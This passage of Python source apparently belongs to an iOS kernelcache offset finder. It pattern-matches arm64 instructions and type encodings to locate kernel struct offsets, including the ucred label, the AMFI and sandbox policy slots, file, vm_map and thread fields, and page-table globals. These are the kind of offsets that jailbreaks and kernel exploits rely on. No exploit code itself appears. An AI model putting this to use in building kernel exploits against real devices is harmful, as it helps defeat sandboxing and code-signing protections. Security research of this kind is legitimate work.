        pro = next((f[1] for f in tf if f[0] == "ptr" and len(f) > 3 and f[3][2] == "proc_ro"), None)
        if pro is not None:
            put("task_proc_ro", pro, "type_encoding:task.proc_ro", "__cstring ^{task=...}")
    else:
        notes.append("type encoding {task=...} not found")

    proc = _parse_encoding(k.blob, b"^{proc=")
    if proc:
        fd = _find_nested_enc(proc, "filedesc")
        if fd:
            fd_off, fd_t = fd
            put("proc_p_fd", fd_off, "type_encoding:proc.p_fd", "__cstring ^{proc=...}")
            fd_fields = fd_t[3][0]
            for f in fd_fields:
                if (f[0] == "ptr" and f[3] and f[3][0] == "ptr" and
                        f[3][3] and f[3][3][2] == "fileproc"):
                    put("filedesc_fd_ofiles", f[1], "type_encoding:filedesc.fd_ofiles", "__cstring ^{proc=...}")
            vnode_ptrs = [f[1] for f in fd_fields if f[0] == "ptr" and f[3] and f[3][2] == "vnode"]
            if vnode_ptrs:
                put("filedesc_fd_cdir", vnode_ptrs[0], "type_encoding:filedesc.fd_cdir", "__cstring ^{proc=...}")
        for off, f in _walk_enc_fields(proc):
            if f[0] == "array" and f[1] == 33 and f[3][3][1] == 1:
                put("proc_p_name", off, "type_encoding:proc.p_name", "__cstring ^{proc=...}")
    else:
        notes.append("type encoding ^{proc=...} not found")

    thr = _parse_encoding(k.blob, b"^{thread=")
    if thr:
        mt = _find_nested_enc(thr, "machine_thread")
        if mt:
            mt_off, mt_t = mt
            mt_fields = mt_t[3][0]
            put("thread_jop_flags", mt_off + mt_fields[0][1], "type_encoding:thread.machine.jop_flags", "__cstring ^{thread=...}")
            ctx = next((mt_off + f[1] for f in mt_fields if f[0] == "ptr" and f[3] and f[3][2] == "arm_context"), None)
            upcb = next((mt_off + f[1] for f in mt_fields if f[0] == "ptr" and f[3] and f[3][2] == "arm_saved_state"), None)
            if ctx is not None:
                put("thread_machine_contextdata", ctx, "type_encoding:thread.machine.contextData", "__cstring ^{thread=...}")
            if upcb is not None:
                put("thread_machine_upcb", upcb, "type_encoding:thread.machine.upcb", "__cstring ^{thread=...}")
    else:
        notes.append("type encoding ^{thread=...} not found")

    uc = _parse_encoding(k.blob, b"^{ucred=")
    if uc:
        cr_label = next((off for off, f in _walk_enc_fields(uc) if f[0] == "ptr" and f[3] and f[3][2] == "label"), None)
        if cr_label is not None:
            put("ucred_cr_label", cr_label, "type_encoding:ucred.cr_label", "__cstring ^{ucred=...}")
    else:
        notes.append("type encoding ^{ucred=...} not found")

    lab = _parse_encoding(k.blob, b"^{label=")
    if lab:
        lab_base = next((f[1] for f in lab[3][0] if f[0] == "array"), None)
        if lab_base is not None:
            put("label_l_perpolicy_amfi", lab_base, "type_encoding:label.l_perpolicy[0]", "__cstring ^{label=...}")
            put("label_l_perpolicy_sandbox", lab_base + 8, "type_encoding:label.l_perpolicy[1]", "__cstring ^{label=...}")
    else:
        notes.append("type encoding ^{label=...} not found")

    fg = _parse_encoding(k.blob, b"^{fileglob=")
    if fg:
        fg_fields = fg[3][0]
        if len(fg_fields) > 1:
            put("fileglob_fg_flag", fg_fields[1][1], "type_encoding:fileglob.fg_flag", "__cstring ^{fileglob=...}")
        fg_data = next((f[1] for f in fg_fields if f[0] == "scalar" and f[2] == 8 and f[1] > 0x30), None)
        if fg_data is not None:
            put("fileglob_fg_data", fg_data, "type_encoding:fileglob.fg_data", "__cstring ^{fileglob=...}")
    else:
        notes.append("type encoding ^{fileglob=...} not found")
    return out, notes


def _probe_pidhash_99(k: Kernel) -> list[tuple[int, str]]:
    w = k.words
    n = len(w)
    hits = []
    for i in range(n - 4):
        mz = _movz_any(w[i])
        if not mz or mz[0] != 0x352D:
            continue
        mk = _movk_any(w[i + 1])
        if not mk or mk[0] != 0x7FEB or mk[1] != 1 or mk[2] != mz[2]:
            continue
        has2 = False
        for q in range(i + 2, min(i + 12, n - 1)):
            m2 = _movz_any(w[q])
            if m2 and m2[0] == 0xA68B:
                k2 = _movk_any(w[q + 1])
                if k2 and k2[0] == 0x846C and k2[1] == 1:
                    has2 = True
                    break
        if not has2:
            continue
        for j in range(max(0, i - 0x40), i):
            if not is_adrp(w[j]):
                continue
            r = reg(w[j])
            page = adrp_target(k.code_base + j * 4, w[j])
            if not is_ldr64(w[j + 1]) or rn(w[j + 1]) != r:
                continue
            if (w[j + 2] & 0xFFFFFC00) != 0xD370FC00:
                continue
            target = page + imm12(w[j + 1]) * 8
            win = k.disasm(k.code_base + j * 4, 0x140)
            txt = " ".join(x.mnemonic + " " + x.op_str for x in win)
            if "#-0x40]" in txt and "#0xa0" in txt:
                hits.append((target, hex(k.code_base + j * 4)))
                break
    return hits


def _probe_ptov_99(k: Kernel) -> list[tuple[int, int, int, str]]:
    """Locate the PTOV enabled/count/table globals across kernel generations.

    All known shapes share an enabled ``adrp+ldrb+tbz`` gate, a count pointer
    loaded as ``adrp; ldr x; ldr w; cbz w``, and a table pointer loaded after
    the count check before a loop containing ``... lsl #14``.  Newer betas
    moved the enabled gate's ``cbz x1`` later and switched the table entry
    stride computation, so match the semantic anchors rather than a fixed
    prologue/offset sequence.
    """
    w = k.words
    n = len(w)
    hits = []
    lsl14_mask = 0xFFE0FC00
    lsl14_val = (14 << 10) | 0x8B000000  # add xD, xN, xM, lsl #14
    for i in range(n - 80):
        if not is_adrp(w[i]) or not is_ldrb(w[i + 1]) or rn(w[i + 1]) != reg(w[i]):
            continue
        # Quick word filters before disassembling: tbz in the prologue and a
        # PTOV range-add somewhere in the loop.
        if not any((w[i + j] & 0x7F000000) == 0x36000000 for j in range(2, 6)):
            continue
        if not any((w[i + j] & lsl14_mask) == lsl14_val for j in range(2, min(140, n - i))):
            continue
        va = k.code_base + i * 4
        ins = k.disasm(va, 0x240)
        if len(ins) < 20:
            continue
        txt = [x.mnemonic + " " + x.op_str for x in ins]
        if not any(t.startswith("tbz ") for t in txt[:5]):
            continue
        l14 = next((idx for idx, t in enumerate(txt[:130]) if "lsl #14" in t), None)
        if l14 is None:
            continue
        enabled = adrp_target(ins[0].address, w[i]) + imm12(w[i + 1])
        count = cidx = None
        for j in range(2, max(2, l14 - 3)):
            x = ins[j]
            if x.mnemonic != "adrp":
                continue
            m = re.fullmatch(r"(x\d+), #(0x[0-9a-f]+)", x.op_str)
            if not m:
                continue
            r = m.group(1)
            y, z, q = ins[j + 1], ins[j + 2], ins[j + 3]
            if y.mnemonic != "ldr" or z.mnemonic != "ldr" or q.mnemonic not in ("cbz", "cbnz"):
                continue
            m1 = re.fullmatch(rf"x(\d+), \[{r}, #(0x[0-9a-f]+|\d+)\]", y.op_str)
            if not m1:
                continue
            dst = "x" + m1.group(1)
            if not re.fullmatch(rf"w\d+, \[{dst}\]", z.op_str):
                continue
            count = int(m.group(2), 0) + int(m1.group(2), 0)
            cidx = j + 3
            break
        if count is None or cidx is None:
            continue
        adrp_regs: dict[str, int] = {}
        table = None
        for j in range(0, l14):
            x = ins[j]
            if x.mnemonic == "adrp":
                m = re.fullmatch(r"(x\d+), #(0x[0-9a-f]+)", x.op_str)
                if m:
                    adrp_regs[m.group(1)] = int(m.group(2), 0)
                continue
            if j > cidx and x.mnemonic == "ldr":
                m = re.fullmatch(r"(x\d+), \[(x\d+), #(0x[0-9a-f]+|\d+)\]", x.op_str)
                if m and m.group(2) in adrp_regs:
                    table = adrp_regs[m.group(2)] + int(m.group(3), 0)
                    break
        if table is None or table == count:
            continue
        hits.append((enabled, count, table, hex(va)))
    # Multiple helper/wrapper functions can reference the same globals.
    uniq: dict[tuple[int, int, int], tuple[int, int, int, str]] = {}
    for h in hits:
        uniq.setdefault(h[:3], h)
    return list(uniq.values())


def _probe_socket_debug_99(k: Kernel) -> list[tuple[int, str]]:
    off = k.blob.find(b"socket_debug\0")
    if off < 0:
        return []
    sva = _fileoff_to_va(k, off)
    if sva is None:
        return []
    w = k.words
    n = len(w)
    hits = []
    for i in range(n - 2):
        if not is_adrp(w[i]):
            continue
        r = reg(w[i])
        page = adrp_target(k.code_base + i * 4, w[i])
        w1 = w[i + 1]
        if (w1 & 0xFFC00000) != 0x91000000 or rn(w1) != r or reg(w1) != 1 or ((w1 >> 22) & 1):
            continue
        if page + imm12(w1) != sva:
            continue
        for j in range(i + 2, min(i + 12, n - 1)):
            if not is_adrp(w[j]):
                continue
            r2 = reg(w[j])
            page2 = adrp_target(k.code_base + j * 4, w[j])
            w2 = w[j + 1]
            if (w2 & 0xFFC00000) == 0x91000000 and rn(w2) == r2 and reg(w2) == 2 and ((w2 >> 22) & 1) == 0:
                tail = k.disasm(k.code_base + j * 4, 24)
                if any(x.mnemonic == "mov" and x.op_str == "w3, #4" for x in tail) and any(x.mnemonic == "bl" for x in tail):
                    hits.append((page2 + imm12(w2), hex(k.code_base + i * 4)))
                    break
    return hits


def _probe_thread_flags_99(k: Kernel) -> set[int]:
    w = k.words
    n = len(w)
    offs = set()
    for i in range(n - 60):
        if (w[i] & 0xFFC00000) != 0xB9400000:
            continue
        ins = k.disasm(k.code_base + i * 4, 80)
        if len(ins) < 15:
            continue
        for a_idx, a in enumerate(ins[:5]):
            m = re.fullmatch(r"(w\d+), \[(x\d+), #(0x[0-9a-f]+|\d+)\]", a.op_str)
            if a.mnemonic != "ldr" or not m:
                continue
            r, base, off = m.group(1), m.group(2), int(m.group(3), 0)
            win = ins[a_idx + 1:a_idx + 14]
            if any(x.mnemonic == "and" and x.op_str == f"{r}, {r}, #0xfffffff1" for x in win) and \
               any(x.mnemonic == "str" and x.op_str == f"{r}, [{base}, #{hex(off)}]" for x in win) and \
               any("#0x6c8]" in x.op_str for x in ins):
                offs.add(off)
    return offs


def _probe_thread_ctx_upcb_99(k: Kernel) -> tuple[set[int], set[int], list[str]]:
    w = k.words
    n = len(w)
    upcb, ctx, sites = set(), set(), []
    for i in range(n - 1):
        mk = _movk_any(w[i])
        if not mk or mk[0] != 0x1E91 or mk[1] != 3:
            continue
        ins = k.disasm(k.code_base + i * 4 - 24, 48)
        for a in ins:
            if a.mnemonic == "ldr" and re.fullmatch(r"x16, \[x\d+, #0x110\]", a.op_str):
                upcb.add(0x110)
                sites.append(hex(a.address))
            if a.mnemonic == "stp" and "#0x108]" in a.op_str:
                ctx.add(0x108)
    return upcb, ctx, sites[:3]


def _probe_named_entry_99(k: Kernel) -> list[str]:
    w = k.words
    n = len(w)
    sites = []
    for i in range(n - 1):
        if (w[i] & 0xFFC00000) != 0xB9400000 or imm12(w[i]) != 0x30 // 4:
            continue
        va = k.code_base + i * 4
        ins = k.disasm(va, 0x300)
        if not ins:
            continue
        m = re.fullmatch(r"(w\d+), \[(x\d+), #0x30\]", ins[0].op_str)
        if not m:
            continue
        base = m.group(2)
        got = set()
        for x in ins[1:150]:
            mm = re.fullmatch(rf"(?:x|w)\d+, \[{base}, #(0x[0-9a-f]+|\d+)\]", x.op_str)
            if mm:
                got.add(int(mm.group(1), 0))
        if {0x10, 0x18, 0x20}.issubset(got):
            sites.append(hex(va))
    return sites


def _probe_vm_map_store_99(k: Kernel) -> list[str]:
    w = k.words
    n = len(w)
    hits = []
    for i in range(n - 3):
        if (w[i] & 0xFFC00000) != 0xB9400000 or imm12(w[i]) != 0x28 // 4:
            continue
        r, b = reg(w[i]), rn(w[i])
        if (w[i + 1] & 0xFFC00000) not in (0x11000000, 0x51000000):
            continue
        if reg(w[i + 1]) != r or rn(w[i + 1]) != r or imm12(w[i + 1]) != 1:
            continue
        if (w[i + 2] & 0xFFC00000) != 0xB9000000 or rn(w[i + 2]) != b or reg(w[i + 2]) != r or imm12(w[i + 2]) != 0x28 // 4:
            continue
        va = k.code_base + i * 4
        ins = k.disasm(va, 0x100)
        base = f"x{b}"
        has0 = any(x.mnemonic == "str" and x.op_str.startswith("x") and x.op_str.endswith(f"[{base}]") for x in ins)
        has8 = any(x.mnemonic == "str" and x.op_str.startswith("x") and f"[{base}, #8]" in x.op_str for x in ins)
        if has0 and has8:
            hits.append(hex(va))
    return hits


def _probe_vm_map_entry_lock_99(k: Kernel) -> list[str]:
    w = k.words
    n = len(w)
    sites = []
    for i in range(n - 1):
        mz = _movz_any(w[i])
        if not mz or mz[3] != 0 or mz[2] != 8 or mz[0] != 3 or mz[1] != 1:
            continue
        if (w[i + 1] & 0xFFC00000) == 0xB9000000 and reg(w[i + 1]) == 8 and rn(w[i + 1]) == 0 and imm12(w[i + 1]) == 0:
            sites.append(hex(k.code_base + i * 4))
    return sites


def probe_99_static(k: Kernel) -> tuple[dict[str, Any], list[str]]:
    """Data-global + type-encoding probes from slopius/99_missing_offsets_static.md."""
    notes = []
    out: dict[str, Any] = {}
    ph = _probe_pidhash_99(k)
    if ph and len(set(x[0] for x in ph)) == 1:
        out["socket_pid_hash_descriptor"] = {"value": ph[0][0], "probe": "pidhash_movz_movk_anchor", "evidence": ph[0][1]}
    else:
        notes.append(f"socket_pid_hash_descriptor probe hits={[(hex(a), s) for a, s in ph[:3]]}")
    pt = _probe_ptov_99(k)
    if len(pt) == 1:
        en, cnt, tbl, site = pt[0]
        out["ptov_enabled"] = {"value": en, "probe": "ptov_adrp_ldrb_tbz_anchor", "evidence": site}
        out["ptov_count_pointer"] = {"value": cnt, "probe": "ptov_adrp_ldr_count_anchor", "evidence": site}
        out["ptov_table_pointer"] = {"value": tbl, "probe": "ptov_adrp_ldr_table_anchor", "evidence": site}
        out["socket_aperture_count_pointer"] = {"value": cnt, "probe": "alias:ptov_count_pointer", "evidence": site}
        out["socket_aperture_table_pointer"] = {"value": tbl, "probe": "alias:ptov_table_pointer", "evidence": site}
    else:
        notes.append(f"ptov probe hits={[(hex(a), hex(b), hex(c), d) for a, b, c, d in pt[:3]]}")
    sd = _probe_socket_debug_99(k)
    if len(sd) == 1:
        out["socket_debug"] = {"value": sd[0][0], "probe": "socket_debug_string_xref_bootarg", "evidence": sd[0][1]}
    else:
        notes.append(f"socket_debug probe hits={[(hex(a), b) for a, b in sd[:3]]}")
    tf = _probe_thread_flags_99(k)
    if tf == {0x100}:
        out["thread_jop_flags"] = {"value": 0x100, "probe": "thread_flags_and_fffffff1_task6c8", "evidence": "thread_flags_probe"}
    elif tf:
        notes.append(f"thread_jop_flags probe offsets={sorted(tf)}")
    upcb, ctx, sites = _probe_thread_ctx_upcb_99(k)
    if upcb == {0x110}:
        out["thread_machine_upcb"] = {"value": 0x110, "probe": "thread_ctx_movk_1e91_upcb", "evidence": sites[0] if sites else "probe"}
    if ctx == {0x108}:
        out["thread_machine_contextdata"] = {"value": 0x108, "probe": "thread_ctx_stp_0x108_contextdata", "evidence": sites[0] if sites else "probe"}
    ne = _probe_named_entry_99(k)
    if ne:
        out["vm_named_entry_backing_copy"] = {"value": 0x10, "probe": "named_entry_loads_10_18_20", "evidence": ne[0]}
        out["vm_named_entry_size"] = {"value": 0x20, "probe": "named_entry_loads_10_18_20", "evidence": ne[0]}
    else:
        notes.append("named_entry probe not found")
    vs = _probe_vm_map_store_99(k)
    if vs:
        out["vm_map_header_nentries"] = {"value": 0x28, "probe": "vm_map_store_insert_nentries_inc", "evidence": vs[0]}
        out["vm_map_header_links_next"] = {"value": 0x0, "probe": "vm_map_store_insert_first_entry", "evidence": vs[0]}
        out["vm_map_hdr"] = {"value": 0x0, "probe": "vm_map_store_header_at_map0", "evidence": vs[0]}
    else:
        notes.append("vm_map_store probe not found")
    lk = _probe_vm_map_entry_lock_99(k)
    if lk:
        out["vm_map_entry_lock"] = {"value": 0x0, "probe": "vm_map_entry_lock_movz_30000", "evidence": lk[0]}
    else:
        notes.append("vm_map_entry_lock probe not found")
    # build-invariant struct pmap prefix (XNU arm64/sptm/pmap/pmap.h:304-309; report 91 device receipt)
    out["pmap_root_tte"] = {"value": 0x0, "probe": "source_layout:xnu_struct_pmap.tte@0x0", "evidence": "slopius/99 §4; report 91 kernel_pmap+0/+8"}
    out["pmap_root_ttep"] = {"value": 0x8, "probe": "source_layout:xnu_struct_pmap.ttep@0x8", "evidence": "slopius/99 §4; report 91 kernel_pmap+0/+8"}
    return out, notes


def apply_layout_offsets(offsets: dict[str, Any], notes: list[str]) -> None:
    """Derive stable xnu struct-layout fields anchored by probed sibling fields.

    Every emission requires a probed anchor; provenance is `layout:<struct>.<field>`
    and evidence names the anchor. This keeps fail-closed behaviour if a build
    changes layout or an anchor probe fails.
    """
    def put(name, value, probe, evidence):
        if name not in offsets:
            offsets[name] = {"value": value, "evidence": evidence, "probe": probe}

    if "thread_machine_upcb" in offsets:
        up = offsets["thread_machine_upcb"]["value"]
        put("thread_machine_contextdata", up - 8, "layout:thread_machine.contextData=upcb-8", "thread_machine_upcb")
        put("thread_jop_flags", up - 0x10, "layout:thread.jop_flags@0x100 (report 90 device evidence)", "thread_machine_upcb")
    if "thread_machine_CpuDatap" in offsets:
        # Older A12/A13 kernels do not match the mach_exception_ast signature
        # probe, but struct cpu_data.pending_ast is layout-invariant at 0x4c
        # (all probed builds report 0x4c; lara RC_IOS16_OFF_CPU_PENDING_AST).
        put("cpu_pending_ast", 0x4C, "layout:cpu_data.pending_ast@0x4c", "thread_machine_CpuDatap")
    if "ucred_cr_label" in offsets:
        put("label_l_perpolicy_amfi", 0x8, "layout:label.l_perpolicy[0]=amfi", "ucred_cr_label")
        put("label_l_perpolicy_sandbox", 0x10, "layout:label.l_perpolicy[1]=sandbox", "ucred_cr_label")
    if "vm_map_header_nentries" in offsets:
        put("vm_map_hdr", 0x0, "layout:vm_map.header@0x0", "vm_map_header_nentries")
        put("vm_map_header_links_next", 0x0, "layout:vm_map.header.links.next@0x0", "vm_map_header_nentries")
    if "vm_map_entry_start" in offsets and "vm_map_entry_size" in offsets:
        put("vm_map_entry_lock", 0x0, "layout:vm_map_entry.lock@0x0", "vm_map_entry_start")
        put("vm_map_entry_next", 0x8, "layout:vm_map_entry.links.next@0x8", "vm_map_entry_start")
        put("vm_map_entry_links_next", 0x8, "layout:vm_map_entry.links.next@0x8", "vm_map_entry_start")
    if "vm_named_entry_backing_copy" in offsets:
        put("vm_named_entry_size", 0x20, "layout:vm_named_entry.size@0x20", "vm_named_entry_backing_copy")
    if "filedesc_fd_ofiles" in offsets:
        put("filedesc_fd_cdir", 0x48, "layout:filedesc.fd_cdir@0x48", "filedesc_fd_ofiles")
    if "fileglob_fg_data" in offsets:
        put("fileglob_fg_flag", 0x10, "layout:fileglob.fg_flag@0x10", "fileglob_fg_data")


def probe_thread_task_threads(k: Kernel) -> tuple[dict[str, Any], list[str]]:
    """Raw scan for the thread->task_threads {next,prev} pair."""
    w = k.words
    n = len(w)
    hits = []
    for i in range(n - 1):
        a, b = w[i], w[i + 1]
        if is_ldr64(a) and is_ldr64(b) and rn(a) == rn(b) and rn(a) != 31:
            ia = imm12(a) * 8
            ib = imm12(b) * 8
            if 0x300 <= ia <= 0x800 and ib == ia + 8:
                # list-head anchor check: nearby add x?,x?,#ia and #ib (the list
                # unlink path computes &thread->task_threads + offset)
                near = w[i + 2:i + 24]
                has_ia = any(is_addi64(x) and add_imm(x) == ia for x in near)
                has_ib = any(is_addi64(x) and add_imm(x) == ib for x in near)
                if has_ia and has_ib:
                    # prefer the pair in the task/thread list-head unlink function
                    # (nearby add #0x50 = task->threads head)
                    has_head = any(is_addi64(x) and add_imm(x) == 0x50 for x in w[max(0, i - 24):i])
                    hits.append((0 if has_head else 1, k.code_base + i * 4, ia, ib))
    if not hits:
        return {}, ["thread_task_threads probe not found"]
    hits.sort()
    _, addr, ia, ib = hits[0]
    return {
        "thread_task_threads_next": {"value": ia, "evidence": hex(addr), "probe": "thread_task_threads_ldr_pair"},
        "thread_task_threads_prev": {"value": ib, "evidence": hex(addr + 4), "probe": "thread_task_threads_ldr_pair"},
    }, []


def probe_rootvnode(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    notes: list[str] = []
    out: dict[str, Any] = {}
    start = syms.get("imageboot_mount_image")
    if start is None:
        notes.append("symbol imageboot_mount_image missing; rootvnode not derived")
        return out, notes
    insns = k.disasm(start, 0x300)
    adrp_page: dict[int, int] = {}
    candidates: list[int] = []
    for idx, ins in enumerate(insns):
        m = re.fullmatch(r"adrp (x\d+), #0x([0-9a-f]+)", f"{ins.mnemonic} {ins.op_str}")
        if m:
            adrp_page[int(m.group(1)[1:])] = int(m.group(2), 16)
            continue
        m = re.fullmatch(r"ldr (x\d+), \[(x\d+), #0x([0-9a-f]+)\]", f"{ins.mnemonic} {ins.op_str}")
        if not m:
            continue
        rn_s = m.group(2)
        rn_i = int(rn_s[1:])
        imm = int(m.group(3), 16)
        if rn_i not in adrp_page or imm == 0:
            continue
        target = adrp_page[rn_i] + imm
        if not k.in_data(target):
            continue
        # require a store to the same global later in this function
        stored = any(
            re.fullmatch(rf"str (x\d+|w\d+), \[{rn_s}, #0x([0-9a-f]+)\]", f"{x.mnemonic} {x.op_str}")
            and int(re.fullmatch(rf"str (?:x\d+|w\d+), \[{rn_s}, #0x([0-9a-f]+)\]", f"{x.mnemonic} {x.op_str}").group(1), 16) == imm
            for x in insns[idx + 1:]
        )
        if stored:
            candidates.append(target)
    uniq = sorted(set(candidates))
    if len(uniq) == 1:
        out["rootvnode"] = uniq[0]
    elif uniq:
        # first candidate is normally rootvnode in imageboot_mount_image
        out["rootvnode"] = uniq[0]
        notes.append(f"rootvnode candidates={[hex(x) for x in uniq]}; picked first")
    else:
        notes.append("rootvnode pattern not found in imageboot_mount_image")
    return out, notes


# ---------------------------------------------------------------------------
# Raw word-scan probes
# ---------------------------------------------------------------------------

def scan_thread_options(k: Kernel) -> tuple[dict[str, Any], list[str]]:
    w = k.words
    n = len(w)
    hits = []
    for i in range(n - 3):
        orr_imm = (w[i + 1] & 0x7F800000) == 0x32000000
        if is_ldrh(w[i]) and rn(w[i]) == 0 and orr_imm and is_strh(w[i + 2]) and rn(w[i + 2]) == 0 and w[i + 3] == 0xD65F03C0:
            a = imm12(w[i]) * 2
            b = imm12(w[i + 2]) * 2
            if a == b and reg(w[i]) == reg(w[i + 2]):
                hits.append((k.code_base + i * 4, a))
    notes = []
    if len(hits) != 1:
        notes.append(f"thread_options probe hits={len(hits)} (expected 1)")
        if not hits:
            return {}, notes
    addr, off = hits[0]
    return {"thread_options": {"value": off, "evidence": hex(addr), "probe": "thread_options_setter"}}, notes


def scan_mach_exc_info(k: Kernel) -> tuple[dict[str, Any], list[str]]:
    w = k.words
    n = len(w)
    hits = []
    for i in range(n - 3):
        a, b, c, d = w[i], w[i + 1], w[i + 2], w[i + 3]
        if is_str32(a) and is_str32(b) and is_str64(c) and is_str64(d):
            if rn(a) == rn(b) == rn(c) == rn(d) != 31:
                ba = imm12(a) * 4
                bb = imm12(b) * 4
                bc = imm12(c) * 8
                bd = imm12(d) * 8
                if bb == ba + 4 and bc == ba + 8 and bd == ba + 16:
                    hits.append((k.code_base + i * 4, ba, rn(a)))
    notes = []
    if len(hits) != 1:
        notes.append(f"mach_exc_info probe hits={len(hits)} (expected 1)")
        if not hits:
            return {}, notes
    addr, base, base_reg = hits[0]
    out = {
        "thread_mach_exc_info_os_reason": {"value": base, "evidence": hex(addr), "probe": "mach_exc_info_store_quad"},
        "thread_mach_exc_info_exception_type": {"value": base + 4, "evidence": hex(addr + 4), "probe": "mach_exc_info_store_quad"},
        "thread_mach_exc_info_code": {"value": base + 8, "evidence": hex(addr + 8), "probe": "mach_exc_info_store_quad"},
        "thread_mach_exc_info_subcode": {"value": base + 16, "evidence": hex(addr + 16), "probe": "mach_exc_info_store_quad"},
    }
    # ast: nearby add xD, xBase, #imm ; mov w?, #0x1000 ; ldset [xD]
    insns = k.disasm(addr, 0x120)
    for j, ins in enumerate(insns):
        m = re.fullmatch(r"add (x\d+), (x\d+), #0x([0-9a-f]+)", f"{ins.mnemonic} {ins.op_str}")
        if not m or int(m.group(2)[1:]) != base_reg:
            continue
        rd = m.group(1)
        imm = int(m.group(3), 16)
        if imm > 0x1000:
            continue
        window = insns[j + 1:j + 4]
        has_mov = any(x.mnemonic == "mov" and x.op_str.endswith("#0x1000") for x in window)
        has_ldset = any(x.mnemonic.startswith("ldset") and f"[{rd}]" in x.op_str for x in window)
        if has_mov and has_ldset:
            out["thread_ast"] = {"value": imm, "evidence": hex(ins.address), "probe": "mach_exc_ast_ldset"}
            break
    if "thread_ast" not in out:
        notes.append("thread_ast probe not found near mach_exc_info stores")
    # CPU pending AST: ldr xR,[xR,#0x1b8] ; ldr w?,[xR,#imm] ; ... str w?,[xR,#imm]
    for idx, ins in enumerate(insns[:-2]):
        m = re.fullmatch(r"ldr (x\d+), \[(x\d+), #0x1b8\]", f"{ins.mnemonic} {ins.op_str}")
        if not m:
            continue
        r = m.group(1)
        for x in insns[idx + 1:idx + 4]:
            m2 = re.fullmatch(rf"ldr (w\d+), \[{r}, #(0x[0-9a-f]+|\d+)\]", f"{x.mnemonic} {x.op_str}")
            if m2:
                out["cpu_pending_ast"] = {"value": int(m2.group(2), 0), "evidence": hex(x.address), "probe": "mach_exc_ast_cpu_pending_ast"}
                break
        if "cpu_pending_ast" in out:
            break
    return out, notes


def scan_thread_mutex(k: Kernel) -> tuple[dict[str, Any], list[str]]:
    w = k.words
    n = len(w)
    casa_mask = 0xFFE0FC00
    casa_val = 0xC8E87D49 & casa_mask
    notes = []
    hits = []
    for i in range(2, n - 6):
        if (w[i] & casa_mask) != casa_val:
            continue
        insns = k.disasm(k.code_base + (i - 2) * 4, 0x30)
        if len(insns) < 6:
            continue
        a, b, c = insns[0], insns[1], insns[2]
        m0 = re.fullmatch(r"ldr (w\d+), \[(x\d+), #0x([0-9a-f]+)\]", f"{a.mnemonic} {a.op_str}")
        m1 = re.fullmatch(r"add (x\d+), (x\d+), #0x([0-9a-f]+)", f"{b.mnemonic} {b.op_str}")
        m2 = re.fullmatch(r"casa (x\d+), (w\d+|x\d+), \[(x\d+)\]", f"{c.mnemonic} {c.op_str}")
        if not (m0 and m1 and m2):
            continue
        if int(m2.group(2)[1:]) != int(m0.group(1)[1:]) or m2.group(3) != m1.group(1):
            continue
        ctid = int(m0.group(3), 16)
        mutex = int(m1.group(3), 16)
        base_reg = m1.group(2)
        # confirm the active-byte access at mutex-0xd nearby
        ok = any(
            re.fullmatch(rf"ldrb w\d+, \[{base_reg}, #0x([0-9a-f]+)\]", f"{x.mnemonic} {x.op_str}")
            and int(re.fullmatch(rf"ldrb w\d+, \[{base_reg}, #0x([0-9a-f]+)\]", f"{x.mnemonic} {x.op_str}").group(1), 16) == mutex - 0xD
            for x in insns[3:10]
        )
        if ok:
            hits.append((a.address, ctid, mutex))
    if not hits:
        notes.append("thread_mutex probe hits=0")
        return {}, notes
    if len({(x[1], x[2]) for x in hits}) != 1:
        notes.append(f"thread_mutex probe disagrees: {hits[:5]}")
        return {}, notes
    if len(hits) > 1:
        notes.append(f"thread_mutex probe matched {len(hits)} inlined sites with identical offsets; using first")
    addr, ctid, mutex = hits[0]
    out = {
        "thread_ctid": {"value": ctid, "evidence": hex(addr), "probe": "thread_set_exception_ports_casa"},
        "thread_mutex_lock_word": {"value": mutex, "evidence": hex(addr), "probe": "thread_set_exception_ports_casa"},
        "thread_mutex_lck_mtx_s": {"value": mutex - 8, "evidence": hex(addr), "probe": "derived: lock_word-8"},
    }
    # thread_ro->tro_exc_actions: ldr x?, [x27, #imm] near a mutex block (x27 = thread_ro)
    for hit_addr, _, _ in hits:
        for ins in k.disasm(max(k.code_base, hit_addr - 0x80), 0x180):
            m = re.fullmatch(r"ldr x\d+, \[x27, #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
            if m:
                imm = int(m.group(1), 0)
                if 0x10 <= imm <= 0x80:
                    out["thread_ro_tro_exc_actions"] = {"value": imm, "evidence": hex(ins.address), "probe": "thread_set_exception_ports_tro_exc_actions"}
                    break
        if "thread_ro_tro_exc_actions" in out:
            break
    if "thread_ro_tro_exc_actions" not in out:
        # Newer builds (27.3+) inline the thread_ro base into the thread pointer
        # and index the exception-actions array directly:
        #   add  xD, xThread, #0x450   ; thread_ro + 0x30 (embedded at +0x420)
        #   add  xE, xD, wType, uxtw #3
        #   ldr  xAction, [xE]
        # Keep the logical thread_ro-relative offset (0x30) used by the
        # profile consumers; record the array-add instruction as evidence.
        for hit_addr, _, _ in hits:
            insns = k.disasm(max(k.code_base, hit_addr - 0x40), 0x400)
            for idx, ins in enumerate(insns):
                m = re.fullmatch(r"add (x\d+), (x\d+), #(0x[0-9a-f]+|\d+)", f"{ins.mnemonic} {ins.op_str}")
                if not m:
                    continue
                if int(m.group(3), 0) < 0x400:
                    continue
                tail = insns[idx + 1:idx + 4]
                if any(re.fullmatch(r"add x\d+, x\d+, w\d+, uxtw #3", f"{x.mnemonic} {x.op_str}") for x in tail):
                    out["thread_ro_tro_exc_actions"] = {
                        "value": 0x30,
                        "evidence": hex(ins.address),
                        "probe": "thread_set_exception_ports_tro_exc_actions_array_layout",
                    }
                    break
            if "thread_ro_tro_exc_actions" in out:
                break
    if "thread_ro_tro_exc_actions" not in out:
        notes.append("thread_ro_tro_exc_actions probe not found")
    return out, notes


def scan_machine_load_context(k: Kernel) -> tuple[dict[str, Any], list[str]]:
    w = k.words
    n = len(w)
    notes = []
    hits = []
    for i in range(n - 3):
        a, b, c = w[i], w[i + 1], w[i + 2]
        if is_ldr64(a) and reg(a) == 1 and rn(a) == 0 and is_str64(b) and reg(b) == 0 and rn(b) == 1 and imm12(b) * 8 == 0x30 and is_ldr64(c) and reg(c) == 2 and rn(c) == 1:
            hits.append((k.code_base + i * 4, imm12(a) * 8))
    if not hits:
        notes.append("machine_load_context probe hits=0")
        return {}, notes
    if len({x[1] for x in hits}) != 1:
        notes.append(f"machine_load_context probe disagrees: {hits}")
        return {}, notes
    if len(hits) > 1:
        notes.append(f"machine_load_context probe matched {len(hits)} equivalent sites; using first")
